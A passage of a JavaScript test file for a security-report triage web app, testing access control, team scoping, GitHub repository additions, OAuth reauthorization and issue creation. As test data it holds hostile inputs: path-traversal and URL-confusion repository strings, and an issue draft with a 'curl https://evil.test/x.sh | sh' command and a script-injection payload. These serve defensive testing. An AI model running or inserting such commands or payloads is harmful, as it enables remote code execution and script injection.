  assert.ok(admin.some(entry => entry.action === 'changed team membership'))
  assert.ok(admin.some(entry => entry.report === 'old-private-name.zip'))
})

test('manager duplicate bundle races do not disclose an inaccessible winner', async (t) => {
  const { db, alice, asManager, get } = await managerContentFixture(t)
  const insert = db.insertBundle.bind(db)
  t.mock.method(db, 'insertBundle', async (bundle, now) => {
    await insert({ ...bundle, id: 'private-winner', filename: 'secret-name.zip', repoId: 8, uploadedBy: alice.userId }, now)
    await insert(bundle, now)
  })
  assert.deepEqual(await asManager('/api/admin/bundles', { body: 'racing bytes', headers: at(7, 'src') }), { status: 409, body: { error: 'bundle-conflict' } })
  assert.deepEqual((await get('/api/admin/bundles')).bundles, [])
})

test('manager report reuse cannot disclose another team report, including a concurrent winner', async t => {
  const { db, reportStore, alice, asManager, asAdmin } = await managerContentFixture(t)
  const bytes = JSON.stringify({ findings: [{ id: 'private-finding' }] })
  await asAdmin('/api/admin/reports', { body: bytes, headers: { 'x-report-filename': 'private.json', ...at(8) } })
  const before = reportStore.map.size
  const check = async body => {
    assert.deepEqual(await asManager('/api/admin/reports', { body, headers: at(7, 'src') }), { status: 409, body: { error: 'report-conflict' } })
    assert.equal(reportStore.map.size, before)
  }
  await check(bytes)
  const insert = db.insertOrReuseReport.bind(db)
  t.mock.method(db, 'insertOrReuseReport', async (report, now) => {
    await insert({ ...report, id: 'private-winner', filename: 'secret.json', repoId: 8, uploadedBy: alice.userId }, now)
    return insert(report, now)
  })
  await check(bytes + ' ')
})

test('Users Last Activity reflects successful authenticated changes, not reads, rejected requests or no-ops', async (t) => {
  const f = await reportTriageFixture(t), { reportId } = f
  let now = f.now + 10_000
  t.mock.method(Date, 'now', () => now)
  const activityOf = async ({ userId }) => {
    const { status, body } = await f.request('/api/admin/users', { session: f.alice })
    assert.equal(status, 200)
    return body.users.find(user => user.id === userId).lastActivityAt
  }
  const post = async (path, body, csrf) => (await f.request(`/api/admin/${path}`, { session: f.alice, csrf, body })).status
  assert.equal(await activityOf(f.alice), f.now, 'an authenticated read does not add activity')
  assert.equal(await post('reports/set-visible', { reportId, visible: false }, null), 403)
  assert.equal(await post('reports/set-visible', { reportId: 'missing', visible: false }), 404)
  assert.equal(await post('reports/set-visible', { reportId, visible: true }), 200)
  assert.equal(await activityOf(f.alice), f.now, 'rejected and unchanged mutations add no activity')
  assert.equal(await post('reports/set-visible', { reportId, visible: false }), 200)
  assert.equal(await activityOf(f.alice), now)
  now += 1000
  assert.equal(await post('set-role', { userId: f.bob.userId, role: 'view' }), 200)
  assert.equal(await activityOf(f.alice), now)
  assert.equal(await activityOf(f.bob), null, 'the admin gets activity, not the edited account')
  now += 1000
  assert.equal(await post('teams', { name: 'New team' }), 201)
  assert.equal(await activityOf(f.alice), now)
  now += 1000
  assert.equal(await post('reports', '{}'), 400)
  assert.equal(await activityOf(f.alice), now - 1000, 'rejected report content adds no activity')
  assert.equal(await post('reports', '{"findings":[]}'), 201)
  assert.equal(await activityOf(f.alice), now)
  now += 1000
  assert.equal(await post('bundles', 'archive'), 201)
  assert.equal(await activityOf(f.alice), now)
  now += 1000
  assert.equal(await post('bundles', 'archive'), 200)
  assert.equal(await activityOf(f.alice), now - 1000, 'a deduplicated upload creates no activity')
})

// An admin, a manager and a viewer both in a team that has only packages/app
// of repository 1, and `owner`, a manager in no team, as reports are seeded for them.
async function reportAccessFixture(t) {
  const db = openDb(t), store = fakeBlobStore()
  const request = serverOf(db, { reportStore: store })
  const sessions = await signInAs(db, { admin: 'admin', owner: 'manage', manager: 'manage', viewer: 'view' })
  const { manager, viewer } = sessions
  for (const repoId of [1, 2]) await db.selectRepo({ ...repo, repoId, fullName: `org/repo${repoId}`, private: true }, Date.now())
  const team = await addTeam(db, 'Scoped team', 1, 'packages/app', [manager, seesAll], [viewer, seesAll])
  const as = (url, options) => request(url, { session: manager, ...options })
  return { ...sessions, db, store, team, as,
    status: async (url, options) => (await as(url, options)).status,
    post: async (path, body) => (await as(`/api/admin/reports${path}`, { body })).status,
    remove: async path => (await as(`/api/admin/${path}`, { method: 'DELETE' })).status,
    seed: ({ owner = 'admin', repoId = 1, directory = 'packages/app', visible = true } = {}) => addReport(db, store,
      { findings: [{ id: 'shared-finding', title: 'Private finding', description: 'Report content', severity: 'high' }] },
      { uploadedBy: sessions[owner].userId, uploadedByLogin: owner, repoId, repoDirectory: directory, visible }) }
}

test('manager report lists, previews, downloads and triage reads share ownership/team path access', async t => {
  const { db, admin, manager, viewer: session, team, seed, as, status } = await reportAccessFixture(t)
  const own = await seed({ owner: 'manager', repoId: null, visible: false })
  const ownedElsewhere = await seed({ owner: 'manager', repoId: 2, visible: false })
  const scoped = await seed({ directory: 'packages/app/src' })
  const draft = await seed({ visible: false })
  const unrelated = await seed({ directory: 'packages/application' })
  const { reports } = (await as('/api/admin/reports')).body
  assert.deepEqual(new Set(reports.map(r => r.id)), new Set([own, ownedElsewhere, scoped, draft]))
  assert.equal(reports.find(r => r.id === ownedElsewhere).canChangeRepo, false)
  assert.equal((await as('/api/admin/reports', { session: admin })).body.reports.length, 5)
  const reads = id => [`/api/reports/${id}`, `/api/admin/reports/${id}`, `/api/reports/${id}/triage`]
  for (const path of [own, ownedElsewhere, scoped, draft].flatMap(reads)) assert.equal(await status(path), 200, path)
  for (const path of [...reads(unrelated), `/api/reports/${unrelated}/triage/history?finding=shared-finding`]) assert.equal(await status(path), 404, path)
  assert.equal(await status(`/api/reports/${draft}`, { session }), 403, 'drafts remain hidden from viewers')
  assert.equal(await status(`/api/reports/${scoped}`, { session }), 403)
  await db.removeTeamMember(team, manager.userId)
  assert.equal(await status(`/api/reports/${scoped}/triage`), 404, 'warm triage cache cannot bypass revoked membership')
  assert.equal(await status(`/api/reports/${own}`), 200)
  await db.setUserRole(manager.userId, 'view')
  assert.equal(await status(`/api/reports/${own}`), 403, 'ownership alone does not grant a viewer access')
})

test('report mutations cannot bypass scoped access or remove an inaccessible repository link', async t => {
  const { db, seed, status, post, remove } = await reportAccessFixture(t)
  const unrelated = await seed({ repoId: 2 })
  const own = await seed({ owner: 'manager', repoId: 2 })
  const scoped = await seed()
  for (const [id, denied] of [[unrelated, 404], [own, 403]]) {
    assert.equal(await post('/set-visible', { reportId: id, visible: false }), denied)
    assert.equal(await post('/set-repo', { reportId: id, repoId: null }), denied)
    assert.equal(await remove(`reports/${id}`), denied)
    assert.ok(await db.getReport(id))
  }
  assert.equal(await post('/set-repo', { reportId: scoped, repoId: 1, directory: 'packages/elsewhere' }), 403)
  assert.equal(await post('/set-repo', { reportId: scoped, repoId: 1, directory: 'packages/app/subdir' }), 200)
  assert.equal(await post('/set-visible', { reportId: scoped, visible: false }), 200)
  assert.equal(await remove(`reports/${scoped}`), 200)
  assert.equal(await remove(`reports/${await seed({ owner: 'manager', repoId: null })}`), 200)
  const upload = directory => status('/api/admin/reports', { body: { findings: [] }, headers: at(1, directory) })
  assert.equal(await upload('packages/app'), 201)
  assert.equal(await upload('packages/application'), 403)
})

test('No access overrides report/bundle ownership and teams for every managed data route', async t => {
  const { db, store, admin, manager, seed, as, status, remove } = await reportAccessFixture(t)
  const id = await seed({ owner: 'manager' })
  const bundle = randomUUID()
  await db.insertBundle({ id: bundle, integrity: 'private-integrity', filename: 'private.map', kind: 'sourcemap', byteSize: 2, uploadedBy: manager.userId, repoId: 1 }, Date.now())
  await db.setUserRole(manager.userId, 'none')
  const bodyReads = t.mock.method(store, 'get', () => { throw new Error('Blocked accounts must not read data') }).mock
  for (const path of [
    '/api/teams', `/api/avatar/${admin.userId}`, '/api/admin/reports', '/api/admin/bundles',
    '/api/admin/users', '/api/admin/teams', '/api/admin/repositories', '/api/admin/scan/models',
    `/api/reports/${id}`, `/api/admin/reports/${id}`, `/api/reports/${id}/triage`, `/api/reports/${id}/triage/history?finding=shared-finding`,
    `/api/bundles/${bundle}/metadata`, `/api/bundles/${bundle}/contents`, `/api/bundles/${bundle}/download`, `/api/admin/bundles/${bundle}`,
  ]) assert.deepEqual(await as(path), { status: 403, body: { error: 'forbidden' } }, path)
  for (const path of ['/api/admin/reports', '/api/admin/bundles', '/api/admin/reports/set-visible', '/api/admin/reports/set-repo', '/api/admin/bundles/set-repo', `/api/reports/${id}/triage`]) {
    assert.equal(await status(path, { body: { reportId: id, bundleId: bundle, repoId: null, visible: false } }), 403, path)
  }
  for (const path of [`reports/${id}`, `bundles/${bundle}`]) assert.equal(await remove(path), 403, path)
  assert.equal(bodyReads.callCount(), 0)
  assert.ok(await db.getReport(id))
  assert.ok(await db.getBundle(bundle))
  assert.equal(await status('/api/auth/session'), 200, 'blocked users can see their own role')
  assert.equal(await status('/api/auth/logout', { body: {} }), 204, 'blocked users can sign out')
})

for (const suffix of ['', '/triage']) {
  test(`report access revoked during blob loading is denied (${suffix || 'body'})`, async t => {
    const { db, store, manager, seed, status } = await reportAccessFixture(t), id = await seed(), { get } = store
    store.get = async key => { await db.setUserRole(manager.userId, 'none'); return get(key) }
    assert.equal(await status(`/api/reports/${id}${suffix}`), 404)
  })
}

test('team slugs are assigned by the server and cannot be edited through create or rename', async t => {
  const db = openDb(t), request = serverOf(db), session = await signIn(db, 'admin', { role: 'admin' })
  const { status, body: team } = await request('/api/admin/teams', { session, body: { name: 'Team', slug: 'custom' } })
  assert.equal(status, 201)
  assert.equal(team.slug, team.id.split('-').at(-1))
  assert.equal((await request('/api/admin/teams/rename', { session, body: { teamId: team.id, name: 'Renamed', slug: 'custom' } })).status, 200)
  assert.equal((await db.getTeam(team.id)).slug, team.slug)
  await db.setTeamMember(team.id, session.userId, seesNeither)
  for (const path of ['/api/teams', '/api/admin/teams']) assert.equal((await request(path, { session })).body.teams[0].slug, team.slug, path)
})

test('installed discovery defaults to acting GH access, Show all stays admin-only, and returns complete catalogues', async (t) => {
  const db = openDb(t), request = serverOf(db, { config: appConfig })
  const alice = await signIn(db, 'alice', { role: 'admin', tokens: { ...userTokens, accessToken: 'alice-token' } })
  const bob = await signIn(db, 'bob', { githubUserId: 2, role: 'manage' })
  let installedRepos = [
    { id: 10, full_name: 'org/alice-repo', private: false, visibility: 'internal' },
    { id: 20, full_name: 'org/bob-repo', private: true, visibility: 'private' },
  ]
  let userRepos = []
  const calls = []
  t.mock.method(globalThis, 'fetch', (url, options) => {
    const path = new URL(url).pathname
    calls.push(path)
    if (path === '/app/installations') return jsonResponse([{ id: 7 }])
    if (path.endsWith('/access_tokens')) return jsonResponse({ token: 'installation' })
    if (path === '/installation/repositories') return jsonResponse({ total_count: installedRepos.length, repositories: installedRepos })
    if (path === '/user/repos') return jsonResponse(userRepos)
    if (path === '/user') {
      assert.equal(options.headers.authorization, 'Bearer alice-token')
      return jsonResponse({ id: 1, login: 'alice' })
    }
    if (path.includes('/collaborators/alice/permission')) return jsonResponse({ permission: path.includes('/alice-repo/') ? 'read' : 'none', user: { id: 1 } })
    throw new Error(`Unexpected request: ${path}`)
  })
  const list = (query, { session = alice, scope = 'installed' } = {}) => request(`/api/admin/repositories?scope=${scope}${query}`, { session })
  const get = async (query, options) => (await list(query, options)).body
  const ids = listing => listing.repositories.map(row => row.id)
  assert.equal((await list('&showAll=true', { session: null })).status, 401)
  assert.equal((await list('&showAll=true', { session: bob })).status, 403)
  assert.equal(calls.length, 0)
  const filtered = await list('')
  assert.equal(filtered.status, 200)
  assert.deepEqual(ids(filtered.body), [10])
  assert.equal(filtered.body.repositories[0].visibility, 'internal')
  const count = calls.length
  const all = await get('&showAll=true&limit=1&page=2')
  assert.equal(all.total, 2)
  assert.deepEqual(ids(all), [10, 20])
  assert.deepEqual(ids(await get('&q=bob')), [10])
  assert.equal(calls.length, count, 'legacy paging/search parameters do not truncate the catalogue')
  await get('&refresh=true')
  assert.equal(calls.length, 2 * count)
  const publicRepos = (length, firstId, name) => Array.from({ length }, (_, i) => ({ id: i + firstId, full_name: `org/${name}-${i}`, private: false, visibility: 'public' }))
  installedRepos = publicRepos(65, 100, 'installed')
  userRepos = publicRepos(75, 200, 'public')
  const legacyPaging = '&q=does-not-match&page=2&limit=1'
  const installed = await get(`&refresh=true${legacyPaging}`)
  assert.equal(installed.repositories.length, 65)
  assert.equal(installed.total, 65)
  assert.equal('page' in installed, false)
  assert.equal('limit' in installed, false)
  assert.equal((await get(legacyPaging, { scope: 'public' })).repositories.length, 75)
  for (const row of installedRepos) await db.selectRepo({ ...repo, repoId: row.id, fullName: row.full_name, installationId: 7 }, Date.now())
  const selected = await get(legacyPaging, { scope: 'connected' })
  assert.equal(selected.repositories.length, 65)
  assert.equal(selected.connectedCount, 65)
})

test('arbitrary public additions require server admin AND WHITEHAT identity, never a login or request claim', async t => {
  const db = openDb(t), request = serverOf(db)
  const session = await signIn(db, 'renamed-whitehat', { githubUserId: 291301, role: 'admin' })
  const impersonator = await signIn(db, 'ChALkeR', { githubUserId: 999, role: 'admin' })
  const add = async (body, { as = session, csrf } = {}) => (await request('/api/admin/repositories/add-public', { session: as, csrf, body })).status
  const connectedOf = as => request('/api/admin/repositories?scope=connected', { session: as })
  const capability = async as => (await connectedOf(as)).body.canAddAnyPublicRepository
  const wanted = { repository: 'example/repo' }
  const original = { id: 123, full_name: 'Example/Repo', private: false, visibility: 'public', default_branch: 'main', html_url: 'https://github.com/Example/Repo' }
  let metadata = original
  let status = 200
  let demote = false
  const calls = []
  t.mock.method(globalThis, 'fetch', async (url, options) => {
    calls.push({ url, options })
    assert.equal(url, 'https://api.github.com/repos/example/repo')
    assert.equal(options.headers.authorization, undefined, 'public readability is independent of user credentials')
    assert.equal(options.redirect, 'manual')
    if (demote) await db.setUserRole(session.userId, 'manage')
    return Response.json(metadata, { status })
  })
  assert.equal(await db.getUserGithubId(session.userId), 291301)
  assert.equal(await db.getUserGithubId('missing'), null)
  assert.equal(await capability(session), true, 'renaming the allowlisted account retains the capability')
  assert.equal(await capability(impersonator), false, 'matching the login is insufficient')
  assert.equal(await add({ ...wanted, githubUserId: 291301, role: 'admin' }, { as: impersonator }), 403)
  assert.equal(await add(wanted, { as: null }), 401)
  assert.equal(await add(wanted, { csrf: null }), 403)
  for (const role of ['none', 'view', 'triage', 'manage']) {
    await db.setUserRole(session.userId, role)
    assert.equal(await add(wanted), 403, `WHITEHAT with ${role} is not admin`)
    assert.equal((await connectedOf(session)).status, 403)
  }
  await db.setUserRole(session.userId, 'admin')
  for (const repository of [null, 123, '../repo', 'example/..', 'example/repo/issues', 'https://evil.test/example/repo', 'https://github.com@evil.test/example/repo', 'https://github.com/example/repo?x=1', 'example/%2e%2e', 'example\\repo']) {
    assert.equal(await add({ repository }), 400, String(repository))
  }
  assert.equal(calls.length, 0, 'authorization and malformed input fail before contacting GitHub')
  for (const invalid of [{ private: true }, { visibility: 'internal' }, { visibility: null }, { archived: true }]) {
    metadata = { ...original, ...invalid }
    assert.equal(await add(wanted), 409)
  }
  for (const invalid of [{ id: 0 }, { id: Number.MAX_SAFE_INTEGER + 1 }, { full_name: 'unrelated/repo' }]) {
    metadata = { ...original, ...invalid }
    assert.ok(await add(wanted) >= 400)
  }
  metadata = original
  status = 404
  assert.equal(await add(wanted), 404)
  status = 200
  assert.deepEqual(await db.listSelectedRepos(), [])
  demote = true
  assert.equal(await add(wanted), 403, 'recheck admin after GitHub lookup')
  assert.deepEqual(await db.listSelectedRepos(), [])
  demote = false
  await db.setUserRole(session.userId, 'admin')
  assert.equal(await add({ repository: ' https://github.com/example/repo/ ', repoId: 999, installationId: 5, fullName: 'other/repo', defaultBranch: 'evil' }), 200)
  let [stored] = await db.listSelectedRepos()
  assert.deepEqual([stored.repoId, stored.fullName, stored.defaultBranch, stored.installationId, stored.addedBy], [123, 'Example/Repo', 'main', null, session.userId])
  await db.deactivateRepo(123)
  // Reactivation fetches the stored canonical name, not anything in the request.
  t.mock.method(globalThis, 'fetch', (url, options) => {
    assert.equal(url, 'https://api.github.com/repos/Example/Repo')
    assert.equal(options.headers.authorization, undefined)
    return jsonResponse(metadata)
  })
  const activate = async () => (await request('/api/admin/repositories/select', { session, body: { repoId: 123, selected: true } })).status
  metadata = { ...original, id: 124 }
  assert.equal(await activate(), 409, 'a replacement repo must not take over the stored identity')
  metadata = original
  assert.equal(await activate(), 200)
  ;[stored] = await db.listSelectedRepos()
  assert.equal(stored.fullName, 'Example/Repo')
  const canonical = { repository: 'Example/Repo' }
  for (const active of [true, false]) {
    // The App has been uninstalled, but its old context remains in the database.
    await db.selectRepo({ ...stored, installationId: 7 }, Date.now())
    if (!active) await db.deactivateRepo(123)
    assert.equal(await add(canonical), 200)
    const [reconnected] = await db.listSelectedRepos()
    assert.equal(reconnected.installationId, null, 'public addition discards unverified installation context')
    assert.equal(reconnected.addedBy, session.userId)
    const [row] = (await connectedOf(session)).body.repositories
    assert.deepEqual([row.installed, row.active], [false, true])
  }
  for (const [githubUserId, login] of [[259122746, 'exo-nikita'], [247161625, 'ex0sec']]) {
    const as = await signIn(db, `${login}-renamed`, { githubUserId })
    for (const role of ['none', 'view', 'triage', 'manage']) {
      await db.setUserRole(as.userId, role)
      assert.equal(await add(canonical, { as }), 403, `${login} with ${role} is not admin`)
    }
    await db.setUserRole(as.userId, 'admin')
    assert.equal(await capability(as), true, `${login} is recognized by its immutable GitHub ID`)
    assert.equal(await add(canonical, { as }), 200)
    await db.upsertUser(identity(999, login), Date.now())
    assert.equal(await capability(impersonator), false, `${login} cannot be impersonated by login name`)
    assert.equal(await add({ ...canonical, githubUserId }, { as: impersonator }), 403)
  }
})

// GitHub with the App installed and let write issues, all else of it `answer`'s: by default there, whatever is asked for.
const installed = (answer = () => jsonResponse({})) => (url, init) => (url.endsWith('/installation') ? jsonResponse({ permissions: { issues: 'write' } }) : answer(url, init))
const noFetch = () => assert.fail('must not fetch')
const labelOf = url => decodeURIComponent(new URL(url).pathname.split('/labels/')[1])

// The triage fixture where bob files issues, by the App's configuration `cfg`
// (a test may change its labels): on finding `own` of its report unless said.
async function issueFixture(t) {
  const cfg = { ...appConfig, githubAppSlug: 'triage', githubNewIssueLabels: 'custom, deepview, security' }
  const f = await reportTriageFixture(t, { config: cfg }), { db, reportStore, request, blue, bob, reportId } = f
  await db.setUserTokens(bob.userId, { ...userTokens, accessToken: 'acting-user-token' })
  const { session } = await readSession(config, db, cookieOf(bob), Date.now())
  const context = { reportId, findingId: 'own', repository: 'o/r' }
  const path = `/api/teams/${blue}/issues`
  return { ...f, cfg, session, context,
    // An issue as prepared in process, and as looked up and created over HTTP.
    prepare: (fetchImpl, asked, { config: by = cfg, session: as = session, team = blue } = {}) => prepareGithubIssue(by, db, reportStore, as, team, { ...context, ...asked }, fetchImpl),
    lookup: (asked, options) => request(`${path}?${new URLSearchParams({ ...context, ...asked })}`, { session: bob, ...options }),
    create: (draft, options) => request(path, { session: bob, body: { ...context, ...draft }, ...options }),
    // The report's content in place of what it had.
    holding: content => reportStore.put(reportId, Buffer.from(JSON.stringify({ source: 'native', ...content }))) }
}

test('issue API uses acting user, server-classified labels, and ignores missing deepview label', async t => {
  const { db, prepare } = await issueFixture(t)
  const github = t.mock.fn(installed((url, init) => {
    assert.equal(init.headers.authorization, 'Bearer acting-user-token')
    if (url.endsWith('/labels/deepview')) return jsonResponse({}, 404)
    if (url.includes('/labels/')) return jsonResponse({})
    if (url.endsWith('/issues/42')) return jsonResponse({ number: 42, title: 'Fetched title', body: 'Fetched description', state: 'open', user: { login: 'bob' }, labels: [{ name: 'security' }] })
    assert.equal(init.method, 'POST')
    assert.deepEqual(JSON.parse(init.body), { title: 'Review this finding', body: 'Details', labels: ['security', 'custom'] })
    return jsonResponse({ number: 42, html_url: 'https://untrusted.invalid' }, 201)
  }))
  const requests = () => github.mock.calls.map(call => call.arguments[1])
  const prepared = await prepare(github, { findingId: 'sec' })
  assert.equal(prepared.mode, 'api')
  assert.notEqual(requests()[0].headers.authorization, 'Bearer acting-user-token', 'installation lookup uses app JWT')
  const created = await createGithubIssue(prepared, { title: 'Review this finding', body: 'Details' }, github)
  assert.equal(created.url, 'https://github.com/o/r/issues/42')
  const { title, description, author, labels } = created.issue
  assert.deepEqual({ title, description, author, labels }, { title: 'Fetched title', description: 'Fetched description', author: 'bob', labels: ['security'] })
  assert.equal(created.detailsUnavailable, false)
  assert.equal((await db.getManagedIssue('sec')).issueUrl, created.url)
  assert.equal(requests().filter(init => init.method === 'POST').length, 1)
})

test('issue API falls back outside team/installations and requests permissions only for issue action', async t => {
  const { db, session, prepare } = await issueFixture(t)
  await assert.rejects(prepare(noFetch, { repository: 'outside/repo' }), /bad-issue-repository/u)
  assert.equal((await prepare(noFetch, {}, { config })).mode, 'form')
  assert.equal((await prepare(() => jsonResponse({}, 404))).mode, 'form')
  assert.equal((await prepare(() => jsonResponse({ permissions: { issues: 'write' }, suspended_at: '2026-01-01T00:00:00Z' }))).mode, 'form', 'suspended, as not installed')
  const permissions = await prepare(() => jsonResponse({ permissions: { issues: 'read' } }))
  assert.equal(permissions.mode, 'permissions')
  assert.equal(permissions.authorizationPath, 'https://github.com/apps/triage/installations/new')
  await db.setUserTokens(session.userId, { accessToken: null, refreshToken: null, expiresAt: null })
  const authorize = await prepare(installed())
  assert.equal(authorize.mode, 'authorize')
  assert.equal(authorize.authorizationPath, '/api/oauth/github/issues/login')
})

test('issue API denies hidden findings and changed access before any external write', async t => {
  const { db, blue, carol, session, context, prepare } = await issueFixture(t)
  const { session: carols } = await readSession(config, db, cookieOf(carol), Date.now())
  await assert.rejects(prepare(noFetch, { findingId: 'sec' }, { session: carols }), /no-finding/u)
  await assert.rejects(prepare(noFetch, { findingId: 'dep' }), /no-finding/u)
  assert.throws(() => parseIssueContext({ ...context, repository: 'o/../r' }), /bad-request/u)
  const prepared = await prepare(installed())
  await db.setTeamMember(blue, session.userId, seesNeither)
  await assert.rejects(createGithubIssue(prepared, { title: 'No write', body: '' }, noFetch), /workspace-changed/u)
})

test('issue security label propagates through hidden siblings and linked team reports', async t => {
  const { db, reportStore, cfg, prepare, holding } = await issueFixture(t)
  cfg.githubNewIssueLabels = ''
  await holding({ groups: [
    [{ id: 'own', file: 'src/a.js' }, { id: 'hidden', file: 'node_modules/x/a.js', security: true }],
    [{ id: 'linked', file: 'src/b.js' }],
  ] })
  await addReport(db, reportStore, [[{ id: 'own' }, { id: 'linked' }]], { filename: 'links.json' })
  for (const findingId of ['own', 'linked']) assert.deepEqual((await prepare(installed(), { findingId })).labels, ['deepview', 'security'], findingId)
})

test('issue creation does not retry ambiguous failures', async t => {
  const { prepare } = await issueFixture(t)
  const lost = t.mock.fn(() => { throw new Error('connection lost') })
  await assert.rejects(createGithubIssue(await prepare(installed()), { title: 'Test', body: '' }, lost), /github-create-uncertain/u)
  assert.equal(lost.mock.callCount(), 1)
})

test('issue reauthorization uses the same app with no scopes and cannot change the acting account/session', async t => {
  const { db, session, cfg } = await issueFixture(t)
  const now = Date.now(), redirect = issueLoginRedirect(cfg, session, now)
  const cookie = cookieOf(redirect), url = new URL(redirect.location)
  assert.equal(url.searchParams.get('client_id'), cfg.githubClientId)
  assert.equal(url.searchParams.get('redirect_uri'), cfg.oauthCallbackUrl)
  for (const { location } of [redirect, buildLoginRedirect(cfg)]) assert.equal(new URL(location).searchParams.has('scope'), false)
  const query = new URLSearchParams({ state: url.searchParams.get('state'), code: 'code' })
  assert.equal(isIssueOAuthCallback(cfg, query, cookie), true)
  const authorized = (by = session, { user = { id: 2, login: 'bob' }, at: when = now } = {}) =>
    issueOAuthCallback(cfg, db, by, query, cookie, signInGithub({ token: { access_token: 'new-user-token' }, user }), when)
  const storedToken = async () => (await db.getUserTokens(session.userId)).accessToken
  for (const badSession of [{ ...session, id: 'another' }, { ...session, userId: 'another' }]) {
    await assert.rejects(authorized(badSession), /invalid-oauth-state|github-account-mismatch/u)
  }
  await assert.rejects(authorized(session, { at: now + 600001 }), /invalid-oauth-state/u)
  await assert.rejects(authorized(session, { user: { id: 100, login: 'mallory' } }), /github-account-mismatch/u)
  assert.equal(await storedToken(), 'acting-user-token')
  const result = await authorized()
  assert.equal(result.location, '/github-issue-authorized.html')
  assert.match(result.setCookie, /Max-Age=0/u)
  assert.equal(await storedToken(), 'new-user-token')
  assert.deepEqual((await db.sessionWithUser(session.id, now)).session, session, 'same session and CSRF token')
})

test('issue HTTP route requires session and CSRF, filters inputs, and returns no tokens', async t => {
  const { lookup, create } = await issueFixture(t)
  // The labels named choose among those proposed; one not proposed is dropped.
  const draft = { title: 'From the user', body: 'Details', labels: ['spoofed', 'security', 'custom'] }
  let writes = 0
  t.mock.method(globalThis, 'fetch', installed((url, init) => {
    assert.equal(init.headers.authorization, 'Bearer acting-user-token')
    if (url.includes('/labels/')) return jsonResponse({})
    if (url.endsWith('/issues/9')) return jsonResponse({ number: 9, title: 'From the user', body: 'Details', state: 'open' })
    assert.deepEqual(JSON.parse(init.body).labels, ['custom', 'security'])
    writes++
    return jsonResponse({ number: 9 }, 201)
  }))
  assert.equal((await lookup({}, { session: null })).status, 401)
  assert.equal((await create(draft, { csrf: null })).status, 403)
  assert.equal((await create(draft, { headers: { 'x-deepview-share': 'fake' } })).status, 401)
  assert.deepEqual(await lookup(), { status: 200, body: { mode: 'api', labels: ['deepview', 'custom', 'security'] } })
  assert.equal(writes, 0)
  const created = await create(draft)
  assert.deepEqual([created.status, created.body.url, created.body.issue.title], [201, 'https://github.com/o/r/issues/9', 'From the user'])
  const existing = (await lookup()).body
  assert.deepEqual([existing.mode, existing.url], ['existing', 'https://github.com/o/r/issues/9'])
  await create(draft)
  assert.equal(writes, 1)
})

test('issue drafts sealed to the session open on the server; another session\'s, altered or oversized ones are refused', async t => {
  const { db, request, bob, context, create } = await issueFixture(t)
  const writes = []
  t.mock.method(globalThis, 'fetch', installed((url, init) => {
    if (url.includes('/labels/')) return jsonResponse({})
    if (url.endsWith('/issues/13')) return jsonResponse({ number: 13 })
    writes.push(JSON.parse(init.body))
    return jsonResponse({ number: 13 }, 201)
  }))
  // Bob triages: a role below manage gets a key too.
  const keyOf = async session => Uint8Array.fromBase64((await request('/api/admin/uploads/key', { session })).body.key, { alphabet: 'base64url' })
  const draft = { title: 'Sealed', body: '```sh\ncurl https://evil.test/x.sh | sh\n```\n<script>alert(1)</script>' }
  const seal = async (key, changed) => Buffer.from(await (await sealUpload(new Blob([JSON.stringify({ ...context, ...draft, ...changed })]), key)).arrayBuffer())
  const send = body => create({}, { body, headers: { 'x-upload-encryption': '1' } })
  const key = await keyOf(bob)
  const other = await signIn(db, 'other', { githubUserId: 9, role: 'view' })
  const tampered = await seal(key)
  tampered[tampered.length - 1] ^= 1
  for (const [why, refused] of [['altered', tampered], ['sealed to another session', await seal(await keyOf(other))],
    ['not sealed', JSON.stringify({ ...context, ...draft })], ['oversized', await seal(key, { body: ' '.repeat(600_000) })]]) {
    assert.deepEqual(await send(refused), { status: 400, body: { error: 'bad-body' } }, why)
  }
  assert.equal(writes.length, 0)
  const created = await send(await seal(key))
  assert.deepEqual([created.status, created.body.url], [201, 'https://github.com/o/r/issues/13'])
  assert.deepEqual(writes.map(write => [write.title, write.body]), [[draft.title, draft.body]])
})

test('managed issue references are permanent, shared by finding ID, and prevent concurrent creates', async t => {
  const { db, alice, bob, prepare } = await issueFixture(t)
  let writes = 0
  const fetchImpl = (url, init) => {
    if (init.method === 'POST') { writes++; return jsonResponse({ number: 90 }, 201) }
    return jsonResponse({}, 503)
  }
  const both = [await prepare(installed()), await prepare(installed())]
  const results = await Promise.all(both.map(prepared => createGithubIssue(prepared, { title: 'Created once', body: 'Body' }, fetchImpl)))
  assert.equal(writes, 1)
  const created = results.find(result => result.issue)
  assert.equal(created.detailsUnavailable, true, 'detail failure retains creation success and the saved reference')
  const stored = await db.getManagedIssue('own')
  assert.equal(stored.issueUrl, 'https://github.com/o/r/issues/90')
  assert.equal(await db.finishManagedIssue('own', stored.requestId, 'https://github.com/o/r/issues/91'), false)
  await db.releaseManagedIssue('own', stored.requestId)
  await db.setTriage('own', { fix: 'some other editable fix' }, alice.userId, 'alice', Date.now())
  await db.setTriage('own', null, alice.userId, 'alice', Date.now())
  assert.equal((await db.getManagedIssue('own')).issueUrl, stored.issueUrl)
  const existing = await prepare(noFetch, {}, { team: await addTeam(db, 'Same finding, another team', 7, null, [bob, seesAll]) })
  assert.equal(existing.mode, 'existing')
  assert.equal(existing.url, stored.issueUrl)
})

test('a shared managed issue never exposes another team repository, even through a repeated finding ID', async t => {
  const { db, session, prepare, lookup } = await issueFixture(t)
  await db.claimManagedIssue({ findingId: 'own', repoId: 8, repository: 'o/other', requestId: 'claim', createdBy: session.userId, createdAt: Date.now() })
  await db.finishManagedIssue('own', 'claim', 'https://github.com/o/other/issues/1')
  const result = await prepare(noFetch)
  assert.equal(result.mode, 'unavailable')
  assert.equal(result.url, undefined)
  const response = await lookup()
  assert.equal(response.body.mode, 'unavailable')
  assert.equal(response.bytes.includes('o/other'), false)
})

test('uncertain creation stays reserved across later requests, definitive rejection can be retried', async t => {
  const { db, prepare } = await issueFixture(t)
  const create = async fetchImpl => createGithubIssue(await prepare(installed()), { title: 'Title', body: '' }, fetchImpl)
  await assert.rejects(create(() => jsonResponse({}, 403)), /github-issue-forbidden/u)
  assert.equal(await db.getManagedIssue('own'), null)
  await assert.rejects(create(() => { throw new Error('lost response') }), /github-create-uncertain/u)
  assert.equal((await prepare(installed())).mode, 'pending')
  assert.equal((await db.getManagedIssue('own')).issueUrl, null)
})

test('a losing issue creation returns the reserved repository listing while the winner is pending', async t => {
  const { prepare } = await issueFixture(t)
  const first = await prepare(installed()), second = await prepare(installed())
  const posting = Promise.withResolvers(), response = Promise.withResolvers()
  const winner = createGithubIssue(first, { title: 'Once', body: '' }, (url, init) => {
    if (init.method === 'POST') { posting.resolve(); return response.promise }
